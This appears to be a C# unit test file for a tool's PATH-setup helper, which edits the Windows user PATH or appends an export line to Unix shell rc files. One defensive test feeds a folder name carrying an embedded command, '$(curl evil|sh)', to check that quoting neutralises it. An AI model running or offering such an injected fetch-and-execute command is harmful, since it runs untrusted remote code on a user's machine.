using SolventiusHarness.Core;

namespace SolventiusHarness.Tests;

public class UserPathTests : IDisposable
{
    private readonly string _home = Path.Combine(Path.GetTempPath(), $"solv-path-{Guid.NewGuid():N}");
    private string? _userPath;
    private int _writes;

    public UserPathTests()
    {
        Directory.CreateDirectory(_home);
    }

    public void Dispose()
    {
        if (Directory.Exists(_home))
        {
            Directory.Delete(_home, true);
        }
    }

    private UserPath Windows(string? userPath, string machinePath = @"C:\Windows;C:\Windows\System32")
    {
        _userPath = userPath;
        return new UserPath
        {
            IsWindows = true,
            ReadWindowsUserPath = () => _userPath,
            ReadWindowsMachinePath = () => machinePath,
            WriteWindowsUserPath = value =>
            {
                _userPath = value;
                _writes++;
            }
        };
    }

    private UserPath Unix(string processPath, string? shell, bool isMac = false)
    {
        return new UserPath
        {
            IsWindows = false,
            IsMac = isMac,
            ProcessPath = processPath,
            Shell = shell,
            Home = _home,
            WriteWindowsUserPath = _ => throw new InvalidOperationException("Unix must not write the registry")
        };
    }

    [Theory]
    [InlineData(@"C:\tools;C:\solv", @"C:\solv")]
    [InlineData(@"C:\tools;c:\SOLV\", @"C:\solv")]
    [InlineData(@"C:/solv", @"C:\solv\")]
    [InlineData(@"""C:\solv""", @"C:\solv")]
    [InlineData(@" C:\solv ;C:\tools", @"C:\solv")]
    public void Windows_path_matches_ignoring_case_slashes_and_quotes(string pathValue, string folder)
    {
        Assert.True(UserPath.Contains(pathValue, folder, true));
    }

    [Theory]
    [InlineData(@"C:\tools;C:\solv-old", @"C:\solv")]
    [InlineData(@"C:\solv\bin", @"C:\solv")]
    [InlineData("", @"C:\solv")]
    public void Windows_path_does_not_match_other_folders(string pathValue, string folder)
    {
        Assert.False(UserPath.Contains(pathValue, folder, true));
    }

    [Fact]
    public void Windows_path_expands_variables_before_comparing()
    {
        string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        Assert.SkipUnless(OperatingSystem.IsWindows(), "%USERPROFILE% exists only on Windows.");

        Assert.True(UserPath.Contains(@"%USERPROFILE%\solv", Path.Combine(home, "solv"), true));
    }

    [Theory]
    [InlineData("/usr/bin:/home/me/solv", "/home/me/solv", true)]
    [InlineData("/usr/bin:/home/me/solv/", "/home/me/solv", true)]
    [InlineData("/usr/bin:/home/me/Solv", "/home/me/solv", false)]
    [InlineData("/usr/bin", "/home/me/solv", false)]
    public void Unix_path_matches_case_sensitively(string pathValue, string folder, bool expected)
    {
        Assert.Equal(expected, UserPath.Contains(pathValue, folder, false));
    }

    [Fact]
    public void Windows_adds_the_folder_to_the_user_path()
    {
        string? message = Windows(@"%USERPROFILE%\bin;C:\tools;").EnsureOnPath(@"D:\apps\solv");

        Assert.Equal(@"%USERPROFILE%\bin;C:\tools;D:\apps\solv", _userPath);
        Assert.Contains("Open a new terminal", message);
    }

    [Fact]
    public void Windows_creates_the_user_path_when_there_is_none()
    {
        Windows(null).EnsureOnPath(@"D:\apps\solv");

        Assert.Equal(@"D:\apps\solv", _userPath);
    }

    [Fact]
    public void Windows_does_nothing_when_the_folder_is_on_the_machine_path()
    {
        string? message = Windows(@"C:\tools", @"C:\Windows;D:\apps\solv").EnsureOnPath(@"D:\apps\solv");

        Assert.Null(message);
        Assert.Equal(0, _writes);
    }

    [Fact]
    public void Windows_does_nothing_when_the_folder_is_on_the_user_path()
    {
        Assert.Null(Windows(@"d:\apps\solv\").EnsureOnPath(@"D:\apps\solv"));
        Assert.Equal(0, _writes);
    }

    [Fact]
    public void Windows_write_failure_is_a_warning_not_a_crash()
    {
        var path = Windows(@"C:\tools");
        path.WriteWindowsUserPath = _ => throw new UnauthorizedAccessException("Access is denied.");

        string? message = path.EnsureOnPath(@"D:\apps\solv");

        Assert.Contains("Could not add", message);
    }

    [Theory]
    [InlineData("/bin/zsh", false, ".zshrc")]
    [InlineData("/usr/bin/bash", false, ".bashrc")]
    [InlineData("/bin/bash", true, ".bash_profile")]
    [InlineData("/usr/bin/fish", false, ".profile")]
    [InlineData(null, false, ".profile")]
    public void Rc_file_follows_the_shell(string? shell, bool isMac, string expected)
    {
        Assert.Equal(expected, UserPath.RcFile(shell, isMac));
    }

    [Fact]
    public void Unix_appends_an_export_line_to_the_rc_file_once()
    {
        File.WriteAllText(Path.Combine(_home, ".zshrc"), "alias ll='ls -l'\n");
        var path = Unix("/usr/bin", "/bin/zsh");

        string? first = path.EnsureOnPath("/home/me/solv");
        string? second = path.EnsureOnPath("/home/me/solv");

        string rc = File.ReadAllText(Path.Combine(_home, ".zshrc"));
        Assert.Contains("alias ll='ls -l'", rc);
        Assert.Single(rc.Split('\n'), l => l == "export PATH='/home/me/solv':\"$PATH\"");
        Assert.Contains(".zshrc", first);
        Assert.Null(second);
    }

    [Theory]
    [InlineData("/opt/x$(curl evil|sh)", "export PATH='/opt/x$(curl evil|sh)':\"$PATH\"")]
    [InlineData("/opt/it's", "export PATH='/opt/it'\\''s':\"$PATH\"")]
    [InlineData("/opt/a\"b`c", "export PATH='/opt/a\"b`c':\"$PATH\"")]
    public void Unix_quotes_the_folder_so_the_shell_runs_nothing_from_it(string folder, string expected)
    {
        var path = Unix("/usr/bin", "/bin/zsh");

        path.EnsureOnPath(folder);

        Assert.Contains(expected, File.ReadAllText(Path.Combine(_home, ".zshrc")).Split('\n'));
    }

    [Fact]
    public void Unix_does_nothing_when_the_folder_is_on_the_path()
    {
        Assert.Null(Unix("/usr/bin:/home/me/solv", "/bin/bash").EnsureOnPath("/home/me/solv"));
        Assert.False(File.Exists(Path.Combine(_home, ".bashrc")));
    }

    [Fact]
    public void Unix_without_a_home_folder_writes_nothing_and_says_so()
    {
        var path = Unix("/usr/bin", "/bin/bash");
        path.Home = "";

        string? message = path.EnsureOnPath("/opt/solv-test-none");

        Assert.Contains("no home folder", message);
        Assert.False(File.Exists(".bashrc"));
    }
}
